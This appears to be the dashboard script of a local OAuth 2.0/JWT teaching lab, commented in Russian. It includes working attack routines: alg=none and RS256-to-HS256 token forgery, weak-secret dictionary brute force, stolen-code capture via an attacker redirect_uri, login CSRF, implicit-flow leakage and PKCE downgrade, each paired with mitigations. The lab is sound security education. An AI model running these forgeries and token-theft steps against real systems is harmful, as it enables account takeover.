'use strict';
/* Dashboard: sequence-диаграмма, JWT-инспектор, панель атак. */

const AS = 'http://localhost:4000';
const CLIENT = 'http://localhost:5001';
const LANES = { browser: 0, client: 1, as: 2, attacker: 3, dashboard: 2 };

// ---------------------------------------------------------------------------
// Утилиты
// ---------------------------------------------------------------------------
const $ = (id) => document.getElementById(id);
const b64uEncode = (bytes) => {
  let bin = '';
  const arr = bytes instanceof Uint8Array ? bytes : new TextEncoder().encode(String(bytes));
  arr.forEach((b) => (bin += String.fromCharCode(b)));
  return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
};
const b64uDecode = (s) => {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  const bin = atob(s + '='.repeat((4 - (s.length % 4)) % 4));
  const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
  return new TextDecoder().decode(bytes);
};
const jwtEncode = (header, payload, sig = '') =>
  `${b64uEncode(JSON.stringify(header))}.${b64uEncode(JSON.stringify(payload))}.${sig}`;

async function pushEvent(from, to, title, detail = '', type = 'note') {
  await fetch('/api/event', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ from, to, title, detail, type }),
  });
}
async function setFlags(body) {
  const r = await fetch('/api/flags', {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
  });
  const st = await r.json();
  renderFlags(st);
  return st;
}
async function pkcePair() {
  const verifier = b64uEncode(crypto.getRandomValues(new Uint8Array(32)));
  const digest = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(verifier));
  return { verifier, challenge: b64uEncode(new Uint8Array(digest)) };
}
async function hmacSign(secretStr, data) {
  const key = await crypto.subtle.importKey(
    'raw', new TextEncoder().encode(secretStr), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  return b64uEncode(new Uint8Array(await crypto.subtle.sign('HMAC', key, new TextEncoder().encode(data))));
}

// Demo-helper: полный authorize без формы (auto=<user>, format=json). Возвращает redirect URL.
async function getAuthRedirect({ user = 'alice', clientId = 'demo-client', redirectUri, scope = 'openid profile email', pkce = true, responseType = 'code' }) {
  const u = new URL(`${AS}/authorize`);
  u.searchParams.set('response_type', responseType);
  u.searchParams.set('client_id', clientId);
  u.searchParams.set('redirect_uri', redirectUri || `${CLIENT}/callback`);
  u.searchParams.set('scope', scope);
  u.searchParams.set('auto', user);
  u.searchParams.set('format', 'json');
  let pair = null;
  if (pkce && responseType === 'code') {
    pair = await pkcePair();
    u.searchParams.set('code_challenge', pair.challenge);
    u.searchParams.set('code_challenge_method', 'S256');
  }
  const r = await fetch(u);
  const data = await r.json();
  if (!r.ok) return { error: data.error_description || data.error };
  return { redirect: data.redirect, verifier: pair && pair.verifier };
}
async function exchangeCode(code, redirectUri, verifier) {
  const body = new URLSearchParams({
    grant_type: 'authorization_code', code, redirect_uri: redirectUri || `${CLIENT}/callback`,
    client_id: 'demo-client',
  });
  if (verifier) body.set('code_verifier', verifier);
  const r = await fetch(`${AS}/token`, { method: 'POST', body });
  const data = await r.json();
  return { ok: r.ok, status: r.status, data };
}
async function callApi(token, endpoint = '/api/profile') {
  const r = await fetch(`${AS}${endpoint}`, { headers: { Authorization: `Bearer ${token}` } });
  const data = await r.json();
  return { ok: r.ok, status: r.status, data };
}
const fmt = (obj) => JSON.stringify(obj, null, 2);

// ---------------------------------------------------------------------------
// Sequence-диаграмма (SSE)
// ---------------------------------------------------------------------------
const diagram = $('diagram');
let lastDetail = null;

function laneCenterPct(idx) { return 12.5 + idx * 25; }

function renderEvent(ev) {
  $('emptyHint')?.remove();
  const from = LANES[ev.from] ?? 0;
  const to = LANES[ev.to] ?? 0;
  const row = document.createElement('div');
  row.className = `ev type-${ev.type || 'http'}`;

  const left = laneCenterPct(Math.min(from, to));
  const width = Math.abs(to - from) * 25;

  const line = document.createElement('div');
  line.className = 'line';
  line.style.left = `${left}%`;
  line.style.width = `${Math.max(width, 1)}%`;
  row.appendChild(line);

  const dot = document.createElement('div');
  dot.className = 'dot';
  dot.style.left = `${laneCenterPct(from)}%`;
  row.appendChild(dot);

  if (from !== to) {
    const head = document.createElement('div');
    head.className = 'arrowhead';
    const color = ev.type === 'attack' ? '#f85149' : ev.type === 'note' ? '#8b949e' : '#58a6ff';
    if (to > from) {
      head.style.left = `calc(${laneCenterPct(to)}% - 11px)`;
      head.style.borderLeft = `8px solid ${color}`;
    } else {
      head.style.left = `calc(${laneCenterPct(to)}% + 3px)`;
      head.style.borderRight = `8px solid ${color}`;
    }
    row.appendChild(head);
  }

  const label = document.createElement('div');
  label.className = 'label';
  label.textContent = ev.title;
  label.style.left = `${laneCenterPct(width ? (from + to) / 2 : from)}%`;
  row.appendChild(label);

  const time = document.createElement('div');
  time.className = 'time';
  time.textContent = new Date(ev.ts).toLocaleTimeString();
  time.style.left = `${laneCenterPct(width ? (from + to) / 2 : from)}%`;
  row.appendChild(time);

  row.addEventListener('click', () => {
    if (lastDetail) lastDetail.remove();
    if (row._open) { row._open = false; lastDetail = null; return; }
    diagram.querySelectorAll('.ev').forEach((e) => (e._open = false));
    row._open = true;
    const d = document.createElement('div');
    d.className = 'ev-detail';
    d.textContent = `${ev.from} → ${ev.to}\n${ev.title}\n${'─'.repeat(40)}\n${ev.detail || '(нет деталей)'}`;
    row.after(d);
    lastDetail = d;
  });

  diagram.appendChild(row);
  row.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
}

function connectEvents() {
  const es = new EventSource('/api/events');
  es.onmessage = (msg) => {
    const ev = JSON.parse(msg.data);
    if (ev.type === 'history') {
      diagram.querySelectorAll('.ev,.ev-detail').forEach((e) => e.remove());
      ev.items.forEach(renderEvent);
      refreshLoot();
    } else {
      renderEvent(ev);
      if (ev.type === 'attack') refreshLoot();
    }
  };
  es.onerror = () => setTimeout(connectEvents, 2000);
}

// ---------------------------------------------------------------------------
// Конфигурация
// ---------------------------------------------------------------------------
const FLAG_DESCS = {
  algNone: 'AS принимает токены с alg=none',
  algConfusion: 'RS256→HS256: публичный ключ как HMAC-секрет',
  weakSecret: 'HS256 подписывается слабым секретом "secret"',
  skipClaims: 'AS не проверяет exp / iss / aud',
  openRedirect: 'AS принимает любой redirect_uri',
  noState: 'Client не использует/не проверяет state',
  implicitFlow: 'AS разрешает response_type=token (implicit)',
  pkceDowngrade: 'AS допускает authorize/token без PKCE',
};

async function loadState() {
  const st = await (await fetch('/api/state')).json();
  renderFlags(st);
}
function renderFlags(st) {
  $('signingAlg').value = st.signingAlg;
  const anyOn = Object.values(st.flags).some(Boolean);
  $('modeSecure').classList.toggle('active', !anyOn);
  $('modeVuln').classList.toggle('active', anyOn);
  const box = $('flagList');
  box.innerHTML = '';
  for (const [name, desc] of Object.entries(FLAG_DESCS)) {
    const item = document.createElement('label');
    item.className = 'flag-item';
    item.innerHTML = `<input type="checkbox" ${st.flags[name] ? 'checked' : ''}>
      <span><span class="fname">${name}</span><br><span class="fdesc">${desc}</span></span>`;
    item.querySelector('input').addEventListener('change', (e) => setFlags({ flags: { [name]: e.target.checked } }));
    box.appendChild(item);
  }
}

$('modeSecure').addEventListener('click', () => setFlags({ mode: 'secure' }));
$('modeVuln').addEventListener('click', () => setFlags({ mode: 'vulnerable' }));
$('signingAlg').addEventListener('change', (e) => setFlags({ signingAlg: e.target.value }));
$('resetBtn').addEventListener('click', async () => {
  await fetch('/api/reset', { method: 'POST' });
  diagram.querySelectorAll('.ev,.ev-detail').forEach((e) => e.remove());
  refreshLoot();
});

// ---------------------------------------------------------------------------
// Запуск потока
// ---------------------------------------------------------------------------
$('openClient').addEventListener('click', async () => {
  await pushEvent('browser', 'client', 'Пользователь нажимает «Войти через OAuth 2.0»', `${CLIENT}/login открывается в новой вкладке`);
  window.open(`${CLIENT}/login`, '_blank');
});

$('autoFlow').addEventListener('click', async () => {
  await pushEvent('browser', 'client', 'Авто-проход: старт (как Alice)', 'Демо: все шаги выполняет скрипт дашборда');
  const { redirect, verifier, error } = await getAuthRedirect({ user: 'alice' });
  if (error) return pushEvent('browser', 'as', `Ошибка: ${error}`, '', 'attack');
  const code = new URL(redirect).searchParams.get('code');
  await pushEvent('browser', 'client', `Callback получен (code=${code.slice(0, 12)}…)`, redirect);
  const ex = await exchangeCode(code, `${CLIENT}/callback`, verifier);
  if (!ex.ok) return pushEvent('as', 'client', `Ошибка обмена: ${ex.data.error}`, ex.data.error_description, 'attack');
  await pushEvent('client', 'as', 'Вызов /userinfo с access_token', 'Bearer-аутентификация');
  const ui = await callApi(ex.data.access_token, '/userinfo');
  await pushEvent('as', 'client', `userinfo → ${ui.data.name || ui.status}`, fmt(ui.data));
  $('jwtInput').value = ex.data.access_token;
  decodeJwt();
});

// ---------------------------------------------------------------------------
// JWT Inspector
// ---------------------------------------------------------------------------
function decodeJwt() {
  const token = $('jwtInput').value.trim();
  const parts = token.split('.');
  if (parts.length !== 3) {
    $('jwtHeader').textContent = '{}'; $('jwtPayload').textContent = '{}'; $('jwtSig').textContent = '—';
    return;
  }
  try {
    $('jwtHeader').textContent = fmt(JSON.parse(b64uDecode(parts[0])));
    const payload = JSON.parse(b64uDecode(parts[1]));
    const now = Math.floor(Date.now() / 1000);
    const human = { ...payload };
    if (payload.iat) human._iat_human = new Date(payload.iat * 1000).toLocaleString();
    if (payload.exp) human._exp_human = `${new Date(payload.exp * 1000).toLocaleString()} ${payload.exp < now ? '⚠ ИСТЁК' : '✓'}`;
    $('jwtPayload').textContent = fmt(human);
    $('jwtSig').textContent = parts[2] ? `${parts[2]}\n\n(подпись над header.payload)` : '(пустая — alg=none?)';
  } catch {
    $('jwtHeader').textContent = 'не удалось декодировать';
  }
}
$('jwtInput').addEventListener('input', decodeJwt);
$('loadLast').addEventListener('click', async () => {
  const t = await (await fetch('/api/last-token')).json();
  if (t.access_token) { $('jwtInput').value = t.access_token; decodeJwt(); }
});
$('loadId').addEventListener('click', async () => {
  const t = await (await fetch('/api/last-token')).json();
  if (t.id_token) { $('jwtInput').value = t.id_token; decodeJwt(); }
});
$('verifyBtn').addEventListener('click', async () => {
  const r = await fetch(`${AS}/api/verify`, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ token: $('jwtInput').value.trim(), audience: 'demo-client' }),
  });
  const v = await r.json();
  const el = $('verifyResult');
  el.className = `small ${v.ok ? 'ok' : 'bad'}`;
  el.textContent = v.ok ? `✓ подпись валидна${v.warning ? ' (⚠ ' + v.warning + ')' : ''}` : `✖ ${v.error}`;
});

// ---------------------------------------------------------------------------
// Атаки
// ---------------------------------------------------------------------------
function resultBox(card) { return card.querySelector('.attack-result'); }
function showResult(card, win, text) {
  const box = resultBox(card);
  box.className = `attack-result show ${win === true ? 'win' : win === false ? 'blocked' : ''}`;
  box.textContent = text;
  const badge = card.querySelector('.status-badge');
  badge.className = `status-badge ${win === true ? 'win' : win === false ? 'blocked' : ''}`;
  badge.textContent = win === true ? 'успех (пробито)' : win === false ? 'заблокировано' : 'инфо';
}
async function runAttack(card, fn) {
  showResult(card, null, 'выполняется…');
  try {
    await fn(card);
  } catch (e) {
    showResult(card, null, `ошибка выполнения: ${e.message}`);
  }
  refreshLoot();
}

const ATTACKS = [
  {
    id: 'algNone',
    title: '1. Подделка токена: alg=none',
    refs: 'CWE-347 · RFC 8725 §2.2 · OWASP API2:2023',
    desc: 'Библиотека доверяет полю alg из токена. Атакующий ставит alg=none и обходит проверку подписи — payload произвольный, например admin:true.',
    prep: { flags: { algNone: true } },
    mitigation: 'Белый список алгоритмов на сервере (только ожидаемый), никогда не доверять alg из токена; библиотека должна отвергать "none" по умолчанию.',
    async run(card) {
      const now = Math.floor(Date.now() / 1000);
      const forged = jwtEncode(
        { alg: 'none', typ: 'JWT' },
        { iss: AS, sub: 'user-alice', name: 'Alice (жертва)', aud: 'demo-client', admin: true, iat: now, exp: now + 3600 });
      await pushEvent('attacker', 'as', 'Подделанный токен (alg=none, admin=true) → /api/profile', forged, 'attack');
      const r = await callApi(forged);
      showResult(card, r.ok, `${r.status}\n${fmt(r.data)}\n\nПодделанный токен:\n${forged}`);
    },
  },
  {
    id: 'algConfusion',
    title: '2. RS256 → HS256 confusion',
    refs: 'CWE-327 · RFC 8725 §2.1 · critical-changelog',
    desc: 'AS подписывает RS256, но валидатор смотрит на alg токена. Атакующий подписывает HMAC, беря ПУБЛИЧНЫЙ ключ (он же /public.pem, он же в JWKS) как секрет.',
    prep: { flags: { algConfusion: true }, signingAlg: 'RS256' },
    mitigation: 'Фиксировать ожидаемый алгоритм при верификации (jwt.verify(token, key, {algorithms:["RS256"]})), не выбирать ключ по alg из токена.',
    async run(card) {
      const pem = await (await fetch(`${AS}/public.pem`)).text();
      const now = Math.floor(Date.now() / 1000);
      const data = jwtEncode({ alg: 'HS256', typ: 'JWT' },
        { iss: AS, sub: 'user-bob', name: 'Bob (атакующий)', aud: 'demo-client', admin: true, iat: now, exp: now + 3600 });
      const sig = await hmacSign(pem, data);
      const forged = `${data}.${sig}`;
      await pushEvent('attacker', 'as', 'Токен подписан HMAC(публичный ключ) → /api/profile', `ключом послужил публичный PEM:\n${pem.split('\n').slice(0, 2).join('\n')}…`, 'attack');
      const r = await callApi(forged);
      showResult(card, r.ok, `${r.status}\n${fmt(r.data)}\n\nПодделанный токен:\n${forged}`);
    },
  },
  {
    id: 'weakSecret',
    title: '3. Брутфорс слабого секрета HS256',
    refs: 'CWE-798 · CWE-521 · OWASP CheatSheet: Secrets',
    desc: 'Подпись HS256 проверяется офлайн: перебираем секреты из словаря, сверяя HMAC. Найдя секрет, подписываем любой токен. Брутфорс идёт прямо в вашем браузере.',
    prep: { flags: { weakSecret: true }, signingAlg: 'HS256' },
    mitigation: 'Секрет ≥ 256 бит из CSPRNG, хранить в секретнице (Vault/KMS), не в коде. А лучше — асимметричные алгоритмы (RS256/EdDSA), публичный ключ бесполезен для подделки.',
    async run(card) {
      const DICT = ['123456', 'password', 'qwerty', 'letmein', 'dragon', 'monkey', 'iloveyou', 'secret', 'secret123', 'changeme', 'admin', 'jwt', 'token', 'supersecret', 'hmac', 'passw0rd', 'shhhh', 'test', 'demo', 'key'];
      // получаем валидный токен, подписанный слабым секретом
      const flow = await getAuthRedirect({ user: 'alice' });
      if (flow.error) return showResult(card, null, 'не удалось получить токен: ' + flow.error);
      const code = new URL(flow.redirect).searchParams.get('code');
      const ex = await exchangeCode(code, `${CLIENT}/callback`, flow.verifier);
      if (!ex.ok) return showResult(card, null, 'обмен кода не удался: ' + fmt(ex.data));
      const token = ex.data.access_token;
      const [h, p, s] = token.split('.');
      const data = `${h}.${p}`;

      let found = null;
      const lines = [`Перехвачен токен: ${data.slice(0, 46)}…`, 'Перебор по словарю (WebCrypto, офлайн):'];
      for (const candidate of DICT) {
        const sig = await hmacSign(candidate, data);
        lines.push(`  ${candidate.padEnd(14)} ${sig === s ? '← СОВПАЛО!' : '✖'}`);
        if (sig === s) { found = candidate; break; }
      }
      if (!found) return showResult(card, null, lines.join('\n') + '\nСекрет не найден в словаре.');

      const now = Math.floor(Date.now() / 1000);
      const forgedData = jwtEncode(JSON.parse(b64uDecode(h)),
        { iss: AS, sub: 'user-bob', name: 'Bob (атакующий)', aud: 'demo-client', admin: true, iat: now, exp: now + 3600 });
      const forged = `${forgedData}.${await hmacSign(found, forgedData)}`;
      await pushEvent('attacker', 'as', `Секрет взломан: "${found}" → подделан admin-токен`, forged, 'attack');
      const r = await callApi(forged);
      showResult(card, r.ok, lines.join('\n') + `\n\nСЕКРЕТ: "${found}"\nПодделанный токен (admin=true):\n${forged}\n\nОтвет API: ${r.status}\n${fmt(r.data)}`);
    },
  },
  {
    id: 'skipClaims',
    title: '4. Пропуск валидации exp / aud',
    refs: 'CWE-613 · CWE-345 · RFC 8725 §3.2/3.4',
    desc: 'Валидатор проверяет подпись, но игнорирует claims. Демо 1: «утёкший» год назад токен всё ещё принимается. Демо 2: токен, выпущенный для evil-client, принимается API demo-client.',
    prep: { flags: { skipClaims: true } },
    mitigation: 'Всегда проверять exp/nbf, iss (точное совпадение), aud (токен предназначен именно этому ресурсу). Короткоживущие access tokens + refresh rotation.',
    async run(card) {
      // Демо 1: истёкший токен
      const expired = await (await fetch(`${AS}/demo/mint?user=alice&aud=demo-client&expOffset=-31536000`)).json();
      const r1 = await callApi(expired.access_token);
      // Демо 2: токен для другого клиента
      const evilFlow = await getAuthRedirect({ user: 'bob', clientId: 'evil-client', redirectUri: 'http://localhost:3000/attacker/capture' });
      let demo2 = 'flow для evil-client не удался: ' + (evilFlow.error || '?');
      let ok2 = null;
      if (!evilFlow.error) {
        const code = new URL(evilFlow.redirect).searchParams.get('code');
        const ex = await exchangeCode(code, 'http://localhost:3000/attacker/capture', evilFlow.verifier);
        if (ex.ok) {
          await pushEvent('attacker', 'as', 'Токен с aud=evil-client предъявлен к API demo-client', ex.data.access_token, 'attack');
          const r2 = await callApi(ex.data.access_token);
          ok2 = r2.ok;
          demo2 = `${r2.status}\n${fmt(r2.data)}`;
        } else demo2 = 'обмен кода не удался: ' + fmt(ex.data);
      }
      await pushEvent('attacker', 'as', 'Истёкший токен (exp минус год) → /api/profile', expired.access_token, 'attack');
      const win = r1.ok || ok2;
      showResult(card, win,
        `ДЕМО 1 — истёкший токен (exp = год назад):\n${r1.status}\n${fmt(r1.data)}\n\n` +
        `ДЕМО 2 — токен для evil-client на API demo-client:\n${demo2}`);
    },
  },
  {
    id: 'openRedirect',
    title: '5. Кража кода через redirect_uri',
    refs: 'CWE-601 · OAuth SecBCP §4.1 · RFC 6749 §10.6',
    desc: 'AS не сверяет redirect_uri с whitelist. Жертва кликает по ссылке настоящего AS, но код улетает на сервер атакующего, который обменивает его на токен.',
    prep: { flags: { openRedirect: true } },
    mitigation: 'Точное сравнение redirect_uri (никаких wildcard/substring), PKCE, привязка redirect_uri при обмене кода на токен (RFC 6749 §4.1.3).',
    async run(card) {
      const EVIL_URI = 'http://localhost:3000/attacker/capture';
      await pushEvent('attacker', 'browser', 'Жертва кликает ссылку: /authorize с чужим redirect_uri',
        `client_id=demo-client (легитимный!)\nredirect_uri=${EVIL_URI} ← сервер атакующего`, 'attack');
      const flow = await getAuthRedirect({ user: 'alice', redirectUri: EVIL_URI });
      if (flow.error) return showResult(card, false, `AS отклонил запрос: ${flow.error}\n\nВ secure-режиме redirect_uri сверяется с whitelist.`);
      // "браузер жертвы" уходит на сервер атакующего
      await fetch(flow.redirect.replace(EVIL_URI, '/attacker/capture')).catch(() => {});
      const code = new URL(flow.redirect).searchParams.get('code');
      await pushEvent('attacker', 'as', 'Атакующий обменивает украденный code на токен', `code=${code}`, 'attack');
      const ex = await exchangeCode(code, EVIL_URI, flow.verifier);
      if (!ex.ok) return showResult(card, null, `Код украден, но обмен не удался (PKCE спас):\n${fmt(ex.data)}`);
      showResult(card, true, `Код перехвачен на ${EVIL_URI}\ncode=${code}\n\nОбмен на токен: ${ex.status}\naccess_token:\n${ex.data.access_token}\n\nАтакующий получил сессию жертвы.`);
    },
  },
  {
    id: 'csrf',
    title: '6. Login CSRF (нет state)',
    refs: 'CWE-352 · RFC 6749 §10.12 · OAuth SecBCP §4.7',
    desc: 'Клиент не проверяет state в callback. Атакующий (bob) проходит authorize, выдёргивает свой code и подсовывает жертве ссылку на callback. Жертва оказывается залогинена в аккаунт атакующего.',
    prep: { flags: { noState: true, pkceDowngrade: true } },
    mitigation: 'Всегда генерировать state (случайный, привязан к сессии), проверять на callback. Дополнительно: SameSite=Strict на cookie сессии, PKCE (verifier есть только у инициатора).',
    async run(card) {
      await pushEvent('attacker', 'as', 'Атакующий (bob) начинает flow и получает СВОЙ code', 'PKCE отключён, иначе обмен не пройдёт без verifier', 'attack');
      const flow = await getAuthRedirect({ user: 'bob', clientId: 'demo-client', redirectUri: `${CLIENT}/callback`, pkce: false });
      if (flow.error) return showResult(card, false, `AS отклонил: ${flow.error}\n(в secure-режиме PKCE обязателен — код без verifier бесполезен)`);
      const code = new URL(flow.redirect).searchParams.get('code');
      const evilLink = `${CLIENT}/callback?code=${code}`;
      await pushEvent('attacker', 'browser', 'Жертве отправлена ссылка на callback с кодом атакующего', evilLink, 'attack');
      window.open(evilLink, '_blank');
      showResult(card, true,
        `Code атакующего: ${code}\n\nОткрыта новая вкладка — это "жертва", кликнувшая по ссылке:\n${evilLink}\n\n` +
        `Посмотрите вкладку: клиент залогинился как Bob (атакующий).\nВсе действия жертвы (платежи, данные) попадут в аккаунт атакующего.\n\n` +
        `В secure-режиме (state включён) callback отклонит запрос: state не совпадёт.`);
    },
  },
  {
    id: 'implicit',
    title: '7. Implicit flow: токен в URL fragment',
    refs: 'OAuth 2.1 (deprecated) · RFC 6749 §10.16 · CWE-522',
    desc: 'response_type=token возвращает access_token прямо во fragment редиректа: токен остаётся в истории браузера, может утечь через скрипты страницы-редиректа, и не требует back-channel.',
    prep: { flags: { implicitFlow: true, openRedirect: true } },
    mitigation: 'Не использовать implicit (удалён в OAuth 2.1). Только Authorization Code + PKCE — токен ходит по back-channel, в URL не светится.',
    async run(card) {
      await pushEvent('attacker', 'as', 'Запрос response_type=token с redirect на страницу атакующего', 'Страница атакующего прочитает location.hash', 'attack');
      const flow = await getAuthRedirect({
        user: 'alice', responseType: 'token',
        redirectUri: 'http://localhost:3000/attacker-implicit.html',
      });
      if (flow.error) return showResult(card, false, `AS отклонил: ${flow.error}\n\nВ secure-режиме implicit flow отключён (как и в OAuth 2.1).`);
      window.open(flow.redirect, '_blank');
      showResult(card, true,
        `AS вернул 302 на страницу атакующего, токен — во fragment:\n${flow.redirect.slice(0, 90)}…\n\n` +
        `Открыта вкладка attacker-implicit.html: она читает location.hash и отправляет токен на /attacker/capture.\n` +
        `Fragment не уходит на сервер AS, но доступен ЛЮБОМУ скрипту страницы и оседает в истории браузера.`);
    },
  },
  {
    id: 'pkceDowngrade',
    title: '8. PKCE downgrade',
    refs: 'RFC 7636 · OAuth SecBCP §2.1.1 · CWE-306',
    desc: 'Код выпущен с code_challenge, но AS при обмене не требует code_verifier. Перехваченный код (из логов, referer, редиректа) обменивается на токен кем угодно.',
    prep: { flags: { pkceDowngrade: true } },
    mitigation: 'Если код выпущен с code_challenge — обмен без валидного code_verifier ОБЯЗАН завершаться ошибкой. Требовать PKCE для всех клиентов, включая confidential (OAuth 2.1).',
    async run(card) {
      await pushEvent('attacker', 'as', 'Атакующий проходит authorize (с PKCE) и перехватывает code', 'Например, код утёк из логов прокси', 'attack');
      const flow = await getAuthRedirect({ user: 'alice' });
      if (flow.error) return showResult(card, false, 'authorize не удался: ' + flow.error);
      const code = new URL(flow.redirect).searchParams.get('code');
      await pushEvent('attacker', 'as', 'Обмен украденного code БЕЗ code_verifier', `code=${code}\ncode_verifier: (опущен)`, 'attack');
      const ex = await exchangeCode(code, `${CLIENT}/callback`, null);
      if (!ex.ok) {
        return showResult(card, false, `${ex.status}\n${fmt(ex.data)}\n\nSecure: без code_verifier обмен отклонён — перехват кода бесполезен.`);
      }
      showResult(card, true, `Обмен БЕЗ code_verifier прошёл: ${ex.status}\naccess_token:\n${ex.data.access_token}\n\nPKCE-защита снята — перехваченный код превращается в токен.`);
    },
  },
];

function renderAttacks() {
  const box = $('attacks');
  for (const atk of ATTACKS) {
    const card = document.createElement('div');
    card.className = 'attack-card';
    card.innerHTML = `
      <h3>${atk.title}<span class="status-badge">не запускалась</span></h3>
      <div class="refs">${atk.refs}</div>
      <p>${atk.desc}</p>
      <div class="btns">
        <button class="small-btn gray prep">Подготовить среду</button>
        <button class="small-btn run">Запустить атаку</button>
      </div>
      <div class="attack-result"></div>
      <details><summary>Митигация</summary><p>${atk.mitigation}</p></details>`;
    card.querySelector('.prep').addEventListener('click', async () => {
      await setFlags({ mode: 'secure', ...atk.prep });
      showResult(card, null, `Среда подготовлена: включены флаги ${JSON.stringify(atk.prep.flags || {})}` +
        (atk.prep.signingAlg ? `, подпись ${atk.prep.signingAlg}` : '') + '. Теперь запускайте атаку.');
    });
    card.querySelector('.run').addEventListener('click', () => runAttack(card, atk.run));
    box.appendChild(card);
  }
}

// ---------------------------------------------------------------------------
// Loot
// ---------------------------------------------------------------------------
async function refreshLoot() {
  try {
    const loot = await (await fetch('/api/loot')).json();
    $('lootBox').textContent = loot.length ? fmt(loot) : 'пусто — атаки с перехватом ещё не запускались';
  } catch { /* ignore */ }
}
$('refreshLoot').addEventListener('click', refreshLoot);

// ---------------------------------------------------------------------------
connectEvents();
loadState();
renderAttacks();
refreshLoot();
